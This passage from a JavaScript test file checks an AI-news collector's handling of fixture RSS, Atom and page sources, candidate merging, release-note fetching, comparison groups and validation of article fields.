      ...CONFIG,
      sources: [
        { id: 'oa', name: 'OpenAI 뉴스', role: 'launch', type: 'feed', url: 'https://f/oa', include: ['agents', 'Codex'], includeTitleOnly: true, exclude: ['customer-stories'], excludeCategories: ['Story'] },
        { id: 'mcp', ...CONFIG.sources.find((s) => s.id === 'mcp'), include: undefined },
        { id: 'hn', name: 'Show HN', role: 'tool', type: 'feed', url: 'https://f/hn', include: ['Claude'], includeTitleOnly: true },
        { id: 'eng', name: 'Anthropic Engineering', role: 'method', type: 'page-links', url: 'https://www.anthropic.com/engineering', pathPattern: '^/engineering/[a-z0-9-]+$', always: true },
        { id: 'empty', name: 'Empty page', role: 'launch', type: 'page-links', url: 'https://f/empty', pathPattern: '^/x/[a-z]+$' },
        { id: 'search', ...CONFIG.sources.find((s) => s.id === 'search') },
      ],
    };
    const day = (engHtml) => ({
      'https://f/oa': '<rss><channel><item><title>How X scales agents</title><link>https://openai.com/index/x</link><pubDate>Tue, 24 Nov 2026 00:00:00 GMT</pubDate><category>Story</category></item><item><title>Introducing Codex agents</title><link>https://openai.com/index/y</link><pubDate>Tue, 24 Nov 2026 00:00:00 GMT</pubDate><category>Product</category></item></channel></rss>',
      'https://f/mcp': atom([
        { title: 'Merge pull request #1 from a/add-x', url: 'https://github.com/p/a/commit/1', date: '2026-11-24T07:00:00Z', html: 'Merge pull request #1\n\nAdd Foo MCP server (HTTP/SSE) (foo-org/foo-mcp)' },
        { title: 'Update README to add badge', url: 'https://github.com/p/a/commit/2', date: '2026-11-24T07:00:00Z', html: 'Update README to add badge (x/y)' },
        { title: 'Merge pull request #3', url: 'https://github.com/p/a/commit/3', date: '2026-11-24T07:00:00Z', html: 'Add Bar MCP server without a repo' },
      ]),
      'https://f/hn': rss([{ title: 'Show HN: Ruflo for Claude Code', url: 'https://github.com/a/ruflo#readme', date: '2026-11-24T08:00:00Z' }]),
      'https://www.anthropic.com/engineering': engHtml,
      'https://f/empty': '<p>Just a moment…</p>',
    });
    const web = (pages) => fixtureWeb((u) => pages[u] ?? searchPages(u) ?? (u.startsWith('https://www.anthropic.com/engineering/') ? '<article><p>' + 'body '.repeat(80) + '</p></article>' : undefined));
    const r = await collect({ config, store, fetchText: web(day('<a href="/engineering/old">Old</a>')).fetchText, now: NOW });
    const all = r.pool.flatMap((c) => c.sources.map((s) => s.url));
    assert.ok(all.includes('https://openai.com/index/y') && !all.includes('https://openai.com/index/x'), 'Story category excluded');
    assert.ok(all.includes('https://github.com/foo-org/foo-mcp'), 'last (owner/repo) on the Add line');
    assert.ok(!all.some((u) => u.includes('/commit/') || u.includes('github.com/x/y') || u.includes('HTTP/SSE')), 'no list commit, no "Update … add", no bogus repo');
    const ruflo = r.pool.filter((c) => c.sources.some((s) => /a\/ruflo/.test(s.url)));
    assert.equal(ruflo.length, 1, '#readme link and search result merge into one candidate');
    assert.deepEqual(ruflo[0].mentions.sort(), ['GitHub 새 저장소(검색)', 'Show HN'].sort());
    const { snapshots } = r.finalize(r.pool.map((p) => p.id));
    assert.ok(!snapshots.some(([id]) => id === 'empty'), 'an empty first answer is not recorded as the baseline');
    for (const [id, s] of snapshots) await store.saveSnapshot(id, s);
    // #6 a curated AI blog post with no keyword in its title is still proposed
    const r2 = await collect({ config, store, fetchText: web(day('<a href="/engineering/old">Old</a><a href="/engineering/the-think-tool">The think tool</a>')).fetchText, now: new Date('2026-11-26T00:00:00Z') });
    assert.ok(r2.pool.some((c) => c.source.url === 'https://www.anthropic.com/engineering/the-think-tool'));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('review (NEON 2026-11-25) #4 #8 #10: anchored release-note sources are not re-fetched; groups skip release items; unknown nested keys refused', async () => {
  const dir = tmp();
  try {
    const store = createStore(dir);
    await store.init();
    const s = (u, t) => ({ id: 'help', name: 'Help', role: 'feature', url: u, title: t, publishedAt: '2026-11-24' });
    await store.saveNotification({ id: '2026-11-25', date: '2026-11-25', createdAt: NOW.toISOString(), candidates: [{
      id: 'c1', type: 'features', title: 'Claude 신기능', summary: 's', tags: ['Claude'], publishedAt: '2026-11-24',
      source: s('https://support.claude.com/rn#2026-11-24', 'Nov 24'),
      sources: [s('https://support.claude.com/rn#2026-11-24', 'Nov 24'), s('https://support.claude.com/rn#2026-11-20', 'Nov 20'), s('https://github.com/anthropics/claude-code/releases/tag/v2', 'v2')],
      content: '### [1] Nov 24\nMonthly recap\n\n### [2] Nov 20\nComputer use\n\n### [3] v2\nAdded skills',
    }] });
    const fetched = [];
    const fetchText = async (u) => (fetched.push(u), { status: 200, body: `<main><p>${'whole changelog page '.repeat(100)}</p></main>` });
    let seenText = '';
    const gen = createGenerator('fake');
    const spy = { ...gen, article: async (cand, text, o) => ((seenText = text), gen.article(cand, text, o)) };
    const r = await completeNotification({ store, notificationId: '2026-11-25', selected: ['c1'], generator: spy, fetchText, catalog: CATALOG, today: '2026-11-25' });
    assert.equal(r.failed.length, 0, JSON.stringify(r.failed));
    assert.deepEqual(fetched, ['https://github.com/anthropics/claude-code/releases/tag/v2'], 'anchored sections are not fetched again');
    assert.match(seenText, /Monthly recap[\s\S]*Computer use[\s\S]*Added skills/, 'the extracted sections are what the generator reads');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
  // #8: a comparison group may not take a release item
  const p = (id, type) => ({ id, score: 3, type, bundle: null, publishedAt: null, source: { url: `https://x/${id}`, title: id, name: 'X' }, sources: [{ url: `https://x/${id}`, title: id, name: 'X' }], mentions: ['X'], content: id });
  const out = pickCandidates([p('p1', 'guide'), p('p2', 'features'), p('p3', 'guide')], { items: [], groups: [{ ids: ['p1', 'p2'], title: 'bad' }, { ids: ['p1', 'p3'], title: 'ok' }] }, { tags: CATALOG.ai.tags });
  assert.deepEqual(out.filter((c) => c.type === 'compare').map((c) => c.title), ['ok']);
  // #10: nested typos are refused instead of being saved and never shown
  const errs = (a) => validateInsight(a, { tags: TAGS }).join('\n');
  assert.match(errs(samples.guide('ins-20261120-aaaa01', { setup: [{ text: 'x', cmd: 'npm i' }] })), /setup\[0\]: unknown field "cmd"/);
  assert.match(errs(samples.guide('ins-20261120-aaaa01', { intro: { what: ['w'], whyNow: ['n'], why: ['typo'] } })), /intro: unknown field "why"/);
  assert.match(errs(samples.compare('ins-20261120-aaaa01', { recommend: [{ situation: 's', pick: 'p', reason: 'r', extra: 'x' }] })), /recommend\[0\]: unknown field "extra"/);
  for (const t of ARTICLE_TYPES) assert.deepEqual(validateInsight(samples[t]('ins-20261120-aaaa01'), { tags: TAGS }), [], t);
});
